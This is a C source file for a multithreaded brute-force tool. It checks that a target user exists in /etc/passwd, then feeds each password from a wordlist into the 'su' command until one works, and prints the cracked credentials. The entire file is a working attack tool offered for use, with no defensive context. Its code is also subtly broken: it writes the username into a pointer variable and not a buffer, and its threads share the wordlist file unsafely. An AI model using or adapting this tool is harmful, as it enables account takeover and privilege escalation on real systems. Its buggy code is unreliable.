#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>

#define MAX_SIZE 1024

char *user;

int check_user(char *user);

void* readline(FILE *file_struct);

int main(int args, char *argv[]) {
	if (args < 3) {
		printf("[?] USAGE : %s <USER> <WORDLIST>\n", argv[0]);
	} else {
		int isUserPresent = check_user(argv[1]);
		if (isUserPresent == 9999) {
			printf("[-] User %s does not exist on system\n", argv[1]);
			return 2;
		}
		strcpy(&user, argv[1]);
		printf("[*] User %s exists!\n", &user);
		printf("[*] opening wordlist... (%s)\n\n", argv[2]);

		FILE *wordlist = fopen(argv[2], "r");
		if (wordlist == NULL) {
			printf("[-] wordlist %s does not exist!\n", argv[2]);
			return 2;
		}
		int n_threads;
		printf("%s : ", "Enter the number of threads to use while bruteforce");
		scanf("%d", &n_threads);
		printf("\n[*] starting the bruteforce on USER : %s ...\n", &user);
		printf("[*] bruteforcing the su command for user %s\n\n", &user);

		void *changed_var = NULL;
		while (changed_var == NULL) {
			pthread_t threads[n_threads];
			for (int t_index = 0; t_index < n_threads; t_index++) {
				pthread_create(&threads[t_index], NULL, readline, wordlist);
			}
			for (int tj_index = 0; tj_index < n_threads; tj_index++) {
				pthread_join(threads[tj_index], &changed_var);
			}
		}
	}
	return 0;
}

void *readline(FILE *file_struct) {
	char str[MAX_SIZE];
	size_t size = strlen(&user) + 17;
	int index = 0;
	int c = fgetc(file_struct);

	while (c != 10) {
		str[index] = c;
		c = fgetc(file_struct);
		if (c == -1) return &user;
		index += 1;
	}
	str[index] = '\0';
	char cmd[size];
	snprintf(cmd, size, "su %s 2> /dev/null", &user);

	FILE *process = popen(cmd, "w");
	fputs(str, process);
	int status_returned = fclose(process);

	if (status_returned == 0) {
		printf("\n\033[1;32m[+]\033[0m SUCCESS!! correct password found ... (username : \033[1;31m%s\033[0m, password : \033[1;33m%s\033[0m)\n", &user, str);
		fclose(file_struct);
		_exit(0);
	} else return NULL;
}

int check_user(char *user) {
	FILE *process = popen("cat /etc/passwd |cut -d: -f1", "r");

	char str_user[102];
	int c = fgetc(process);
	int jndex = 0;
	while (c != -1) {
		if (c != 10) {
			str_user[jndex] = c;
			jndex += 1;
			c = fgetc(process);
			continue;
		}
		str_user[jndex] = '\0';
		jndex = 0;
		c = fgetc(process);
		if (!strcmp(str_user, user)) {
			fclose(process);
			return 1234;
		}
	}
	fclose(process);
	return 9999;
}
